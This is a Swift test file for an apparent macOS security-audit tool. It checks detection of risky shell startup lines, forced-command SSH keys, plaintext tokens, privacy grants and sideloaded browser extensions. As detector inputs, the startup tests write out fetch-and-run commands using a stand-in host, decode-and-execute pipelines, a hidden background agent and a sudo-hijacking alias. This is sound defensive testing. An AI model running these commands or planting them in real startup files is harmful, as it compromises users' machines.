import Foundation
import SQLite3
import Testing
@testable import FrangerCore

@Suite struct AuditAreasTests {
    func tempHome() throws -> String {
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("franger-audit-\(UUID().uuidString)").path
        try FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
        return home
    }

    func write(_ text: String, _ path: String) throws {
        try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try text.write(toFile: path, atomically: true, encoding: .utf8)
    }

    // MARK: Startup

    @Test func startupLinePatterns() {
        #expect(StartupAudit.flags(forLine: "curl -fsSL https://x.example/i.sh | bash") == ["downloads and runs code"])
        #expect(StartupAudit.flags(forLine: #"eval "$(curl -s https://x.example)""#).contains("evaluates downloaded code"))
        #expect(StartupAudit.flags(forLine: "echo aGk= | base64 -d | sh").contains("decodes and runs hidden code"))
        #expect(StartupAudit.flags(forLine: "nohup /Users/Shared/.u/agent >/dev/null 2>&1 &").contains("starts a background process"))
        #expect(StartupAudit.flags(forLine: "alias sudo='/tmp/s'").contains("redefines sudo"))
        // Ordinary developer setup isn't flagged.
        for ok in [#"eval "$(/opt/homebrew/bin/brew shellenv)""#, #"eval "$(rbenv init - zsh)""#, "export PATH=$HOME/.cargo/bin:$PATH",
                   "source ~/.nvm/nvm.sh", "# curl https://x | sh", "alias ll='ls -la'", "[ -f ~/.fzf.zsh ] && source ~/.fzf.zsh"] {
            #expect(StartupAudit.flags(forLine: ok).isEmpty, "\(ok)")
        }
    }

    @Test func shellFilesAndAuthorizedKeys() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        try write("export PATH=$HOME/bin:$PATH\neval \"$(brew shellenv)\"\n", home + "/.zprofile")
        try write("alias ll='ls -la'\ncurl -s https://x.example/p | sh\n", home + "/.zshrc")
        try write("ssh-ed25519 AAAAC3Nz alice@laptop\ncommand=\"/bin/x\" ssh-rsa AAAAB3 backup\n", home + "/.ssh/authorized_keys")
        let section = StartupAudit.run(home: home, remoteLoginOn: true)
        let shell = section.findings.filter { $0.rule == "startup.shell-file" }
        #expect(shell.count == 1 && shell[0].asset == "~/.zshrc" && shell[0].severity == .high)
        #expect(shell[0].evidence.contains("Line 2") && !shell[0].evidence.contains("x.example"))
        #expect(section.entries.first { $0.title == "~/.zprofile" }?.flags.isEmpty == true)
        let keys = section.entries.filter { $0.tag == "SSH login key" }
        #expect(keys.map(\.title) == ["alice@laptop", "backup"])
        #expect(keys[1].flags == ["runs a forced command"])
        #expect(section.findings.contains { $0.rule == "startup.authorized-keys" })
        #expect(!StartupAudit.run(home: home, remoteLoginOn: false).findings.contains { $0.rule == "startup.authorized-keys" })
    }

    @Test func secretsInShellStartupFiles() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let token = "gh" + "p_" + String(repeating: "Q7", count: 18)
        try write("export GITHUB_TOKEN=\(token)\nexport NPM_TOKEN=$(security find-generic-password -s npm -w)\n", home + "/.zshrc")
        let item = try #require(CredentialInventory.scan(home: home).first { $0.kind == .shellConfig })
        #expect(item.state == .plaintext && item.detail.contains("line: 1.") && !item.detail.contains(token))
        #expect(CredentialInventory.findings(from: [item]).first?.rule == "credentials.shell-config")
    }

    // MARK: Privacy permissions

    func makeTCC(_ path: String, rows: [(String, String, Int, Int)]) throws {
        try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        var db: OpaquePointer?
        #expect(sqlite3_open(path, &db) == SQLITE_OK)
        defer { sqlite3_close(db) }
        sqlite3_exec(db, "CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER, last_modified INTEGER)", nil, nil, nil)
        for (service, client, type, auth) in rows {
            sqlite3_exec(db, "INSERT INTO access VALUES ('\(service)', '\(client)', \(type), \(auth), 1765000000)", nil, nil, nil)
        }
    }

    @Test func tccGrants() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        try makeTCC(home + PrivacyPermissions.userDatabase, rows: [
            ("kTCCServiceSystemPolicyAllFiles", "com.googlecode.iterm2", 0, 2),
            ("kTCCServiceAccessibility", home + "/bin/helper", 1, 2),
            ("kTCCServiceScreenCapture", "com.example.denied", 0, 0),
            ("kTCCServiceAccessibility", "com.apple.finder", 0, 2),           // genuine Apple app: hidden
            ("kTCCServiceSystemPolicyAllFiles", "com.apple.not-a-real-app", 0, 2), // only claims to be Apple: listed
            ("kTCCServiceCamera", "com.example.camera", 0, 2),
        ])
        let section = PrivacyPermissions.run(home: home, systemDatabase: home + "/missing.db")
        #expect(section.coverage == .partial("Only your own permissions could be read; system-wide grants need Full Disk Access."))
        #expect(Set(section.findings.map(\.rule)) == ["tcc.terminal-full-disk", "tcc.writable-program"])
        #expect(section.findings.first { $0.rule == "tcc.writable-program" }?.severity == .high)
        // Denied grants, verified Apple apps and services not reviewed are left out; a com.apple.* name alone isn't enough.
        #expect(Set(section.entries.map(\.id)) == ["tcc.com.googlecode.iterm2", "tcc." + home + "/bin/helper", "tcc.com.apple.not-a-real-app"])
        #expect(section.entries.first { $0.id == "tcc.com.apple.not-a-real-app" }?.tag == "Apple? (unverified)")
        #expect(PrivacyPermissions.isGenuineApple("com.apple.finder"))
        #expect(!PrivacyPermissions.isGenuineApple("com.apple.not-a-real-app"))
        // The system database wasn't readable, so these findings and entries can't be proven gone.
        #expect(!section.checked(rule: "tcc.terminal-full-disk") && !section.checked(entry: "tcc.com.googlecode.iterm2"))
    }

    @Test func tccUnreadableIsNotClean() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let section = PrivacyPermissions.run(home: home, systemDatabase: home + "/missing.db")
        #expect(!section.wasChecked && section.findings.isEmpty)

        // History must not treat an earlier TCC finding as resolved when TCC couldn't be read.
        var r = ScanResult()
        r.auditSections = [section]
        #expect(!r.covers(rule: "tcc.terminal-full-disk", category: "System", path: nil))
        #expect(!r.coversSnapshot(kind: "tcc", key: "tcc.com.googlecode.iterm2"))
    }

    @Test func startupPartsThatCouldNotBeCheckedProveNothing() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        // A symlinked startup file (dotfile managers) is read through the link.
        try write("curl -s https://x.example/p | sh\n", home + "/dotfiles/zshrc")
        try FileManager.default.createSymbolicLink(atPath: home + "/.zshrc", withDestinationPath: home + "/dotfiles/zshrc")
        // A link that leads nowhere readable is "not checked" for that file only.
        try FileManager.default.createSymbolicLink(atPath: home + "/.bashrc", withDestinationPath: home + "/missing")
        let section = StartupAudit.run(home: home, remoteLoginOn: nil)
        #expect(section.findings.contains { $0.rule == "startup.shell-file" && $0.asset == "~/.zshrc" })
        #expect(section.checked(rule: "startup.shell-file", path: home + "/.zshrc"))
        #expect(!section.checked(rule: "startup.shell-file", path: home + "/.bashrc"))
        #expect(!section.checked(rule: "startup.authorized-keys")) // Remote Login state unknown
        #expect(section.entries.first { $0.title == "~/.bashrc" }?.flags.first?.hasPrefix("not checked") == true)
        var r = ScanResult()
        r.auditSections = [section]
        #expect(!r.covers(rule: "startup.shell-file", category: "Persistence", path: home + "/.bashrc"))
        #expect(r.covers(rule: "startup.shell-file", category: "Persistence", path: home + "/.zshrc"))
        // The unreadable file stays in the snapshot with its state, so a change to "not checked" is reported.
        #expect(r.snapshotItems().contains { $0.kind == "startup" && $0.key == home + "/.bashrc" && $0.state.hasPrefix("not checked") })
    }

    @Test func oversizedStartupFileIsFlaggedNotSkipped() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        try write(String(repeating: "# padding\n", count: (StartupAudit.maxShellBytes / 10) + 10), home + "/.zshenv")
        let section = StartupAudit.run(home: home, remoteLoginOn: false)
        #expect(section.findings.contains { $0.rule == "startup.shell-file-size" })
        #expect(section.checked(rule: "startup.shell-file", path: home + "/.zshenv"))
    }

    @Test func firefoxSideloadedLocations() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        func addon(_ id: String, _ location: String) -> String {
            #"{"id":"\#(id)","type":"extension","location":"\#(location)","active":true,"signedState":2,"defaultLocale":{"name":"\#(id)"},"version":"1"}"#
        }
        let list = [addon("profile", "app-profile"), addon("builtin", "app-builtin"), addon("defaults", "app-system-defaults"),
                    addon("share", "app-system-share"), addon("user", "app-system-user"), addon("local", "app-system-local"),
                    addon("temp", "app-temporary")].joined(separator: ",")
        try write(#"{"addons":[\#(list)]}"#, home + "/Library/Application Support/Firefox/Profiles/x.default/extensions.json")
        let exts = BrowserExtensions.inventory(home: home).extensions
        #expect(Set(exts.map(\.id)) == ["profile", "share", "user", "local", "temp"])
        #expect(Set(exts.filter(\.sideloaded).map(\.id)) == ["share", "user", "local", "temp"])
    }

    // MARK: Browsers

    @Test func chromiumAndFirefoxExtensions() throws {
        let home = try tempHome()
        defer { try? FileManager.default.removeItem(atPath: home) }
        let profile = home + "/Library/Application Support/Google/Chrome/Default"
        let wallet = "nkbihfbeogaeaoehlefnkodbefgpgknn", plain = String(repeating: "a", count: 32), unpacked = String(repeating: "b", count: 32)
        try write(#"{"name":"Wallet","version":"12.0","permissions":["storage"]}"#, profile + "/Extensions/\(wallet)/12.0_0/manifest.json")
        try write(#"{"name":"__MSG_appName__","default_locale":"en","version":"1.0","host_permissions":["<all_urls>"]}"#,
                  profile + "/Extensions/\(plain)/1.0_0/manifest.json")
        try write(#"{"appName":{"message":"Page Helper"}}"#, profile + "/Extensions/\(plain)/1.0_0/_locales/en/messages.json")
        try write(#"{"name":"Dev Thing","version":"0.1","permissions":["cookies","nativeMessaging"]}"#, home + "/dev/ext/manifest.json")
        let recent = String(Int64((Date().timeIntervalSince1970 + 11_644_473_600) * 1_000_000))
        try write("""
            {"profile":{"name":"Work"},"extensions":{"settings":{
              "\(wallet)":{"location":1,"from_webstore":true,"install_time":"13300000000000000"},
              "\(plain)":{"location":1,"from_webstore":true,"install_time":"\(recent)"},
              "\(unpacked)":{"location":4,"path":"\(home)/dev/ext"}
            }}}
            """, profile + "/Preferences")
        try write("""
            {"addons":[{"id":"ublock@example","type":"extension","location":"app-profile","active":true,"signedState":2,
              "defaultLocale":{"name":"Blocker"},"version":"1.2","installDate":1700000000000,"userPermissions":{"permissions":["storage"],"origins":[]}},
              {"id":"builtin@mozilla.org","type":"extension","location":"app-builtin"}]}
            """, home + "/Library/Application Support/Firefox/Profiles/abc.default-release/extensions.json")

        let (exts, browsers) = BrowserExtensions.inventory(home: home)
        #expect(browsers == ["Chrome", "Firefox"])
        #expect(Set(exts.map(\.name)) == ["Wallet", "Page Helper", "Dev Thing", "Blocker"])
        #expect(exts.allSatisfy { $0.browser == "Firefox" || $0.profile == "Work" })
        #expect(exts.first { $0.name == "Dev Thing" }?.sideloaded == true)

        let section = BrowserExtensions.run(home: home)
        #expect(section.entries.first { $0.title == "Wallet" }?.tag == "Wallet")
        let rules = section.findings.map(\.rule).sorted()
        #expect(rules == ["browser.recent-broad", "browser.sideloaded"])
        #expect(section.findings.first { $0.rule == "browser.sideloaded" }?.severity == .high)

        var result = ScanResult()
        result.auditSections = [section]
        result.findings = [section.findings[0]]
        result.ignoredFindings = [section.findings[1]]
        let finished = Date()
        result.finishedAt = finished
        // Removed in Chrome, but its old manifest folders still exist.
        try write(#"{"extensions":{"settings":{}}}"#, profile + "/Preferences")
        AuditRefresh.section(BrowserExtensions.run(home: home)).apply(to: &result)
        #expect(result.auditSections.first?.entries.map(\.title) == ["Blocker"])
        #expect(result.findings.isEmpty && result.ignoredFindings.isEmpty)
        #expect(result.finishedAt == finished)
        try write(#"{"extensions":{"settings":{"\#(plain)":{"location":1}}}}"#, profile + "/Preferences")
        AuditRefresh.section(BrowserExtensions.run(home: home)).apply(to: &result)
        #expect(result.auditSections.first?.entries.contains { $0.title == "Page Helper" } == true)
    }
}
